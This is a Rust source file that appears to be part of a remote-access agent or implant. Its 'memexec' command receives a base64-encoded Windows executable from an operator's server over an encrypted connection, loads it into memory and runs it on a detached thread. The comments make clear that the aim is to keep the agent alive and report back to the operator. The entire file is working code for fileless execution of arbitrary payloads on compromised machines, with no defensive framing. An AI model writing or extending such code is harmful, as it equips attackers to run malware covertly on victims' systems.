use base64::Engine;

use crate::secure_write;
use super::CommandContext;

/// Wrapper that makes the memexec loader movable to another thread.
///
/// ExeLoader stores the entry point as a raw pointer, so Rust will not let us
/// move it into a thread. The pointer is just code we are about to execute;
/// the wrapper documents that we take responsibility for the move.
/// (The memexec crate is a Windows-only dependency.)
#[cfg(target_os = "windows")]
struct SendExeLoader(memexec::peloader::ExeLoader);

// SAFETY: the loader is only ever used inside the spawned thread below.
#[cfg(target_os = "windows")]
unsafe impl Send for SendExeLoader {}

/// Runs the payload entry point. Takes the wrapper by value so the spawned
/// closure captures the whole Send wrapper (not just its !Send field).
#[cfg(target_os = "windows")]
fn run_payload_entry_point(loader: SendExeLoader) {
    unsafe {
        loader.0.invoke_entry_point();
    }
}

pub fn dispatch(ctx: &mut CommandContext<'_>) -> bool {
    match ctx.tokens[0] {
        #[cfg(feature = "memexec")]
        "memexec" => {
            println!("Executing PE from memory.");
            if ctx.tokens.len() < 2 {
                let _ = secure_write(ctx.tcpstream_write, b"Error: Usage: memexec <base64_encoded_pe>\0", ctx.encryption_key);
                return true;
            }
            let b64_data = ctx.tokens[1];
            match base64::engine::general_purpose::STANDARD.decode(b64_data) {
                Ok(pe_bytes) => {
                    #[cfg(target_os = "windows")]
                    {
                        // Load the PE first - mapping sections, relocations and
                        // imports all happen inside ExeLoader::new - so genuine
                        // loader failures get reported to the operator.
                        unsafe {
                            match memexec::peparser::PE::new(&pe_bytes) {
                                Ok(pe) => match memexec::peloader::ExeLoader::new(&pe) {
                                    Ok(loader) => {
                                        // Answer the server BEFORE running the entry
                                        // point: a payload whose C runtime calls
                                        // ExitProcess on the way out takes the whole
                                        // agent process with it, and the operator
                                        // would never get a response.
                                        let _ = secure_write(ctx.tcpstream_write, b"PE executed from memory successfully.\0", ctx.encryption_key);
                                        // Run the entry point on a detached thread so
                                        // the agent keeps serving commands even when
                                        // the payload never returns.
                                        let loader = SendExeLoader(loader);
                                        std::thread::spawn(move || {
                                            run_payload_entry_point(loader);
                                        });
                                    }
                                    Err(e) => {
                                        let msg = format!("memexec error: {:?}", e);
                                        let _ = secure_write(ctx.tcpstream_write, msg.as_bytes(), ctx.encryption_key);
                                    }
                                },
                                Err(e) => {
                                    let msg = format!("memexec error: {:?}", e);
                                    let _ = secure_write(ctx.tcpstream_write, msg.as_bytes(), ctx.encryption_key);
                                }
                            }
                        }
                    }
                    #[cfg(not(target_os = "windows"))]
                    {
                        let msg = format!(
                            "Warning: memexec for PE on {} is limited. \
                             Received {} bytes. PE memory execution requires Windows. \
                             Consider using 'exec' with Wine or transferring to a Windows host.",
                            std::env::consts::OS, pe_bytes.len()
                        );
                        let _ = secure_write(ctx.tcpstream_write, msg.as_bytes(), ctx.encryption_key);
                    }
                }
                Err(e) => {
                    let msg = format!("Base64 decode error: {}", e);
                    let _ = secure_write(ctx.tcpstream_write, msg.as_bytes(), ctx.encryption_key);
                }
            }
            true
        }

        _ => false,
    }
}
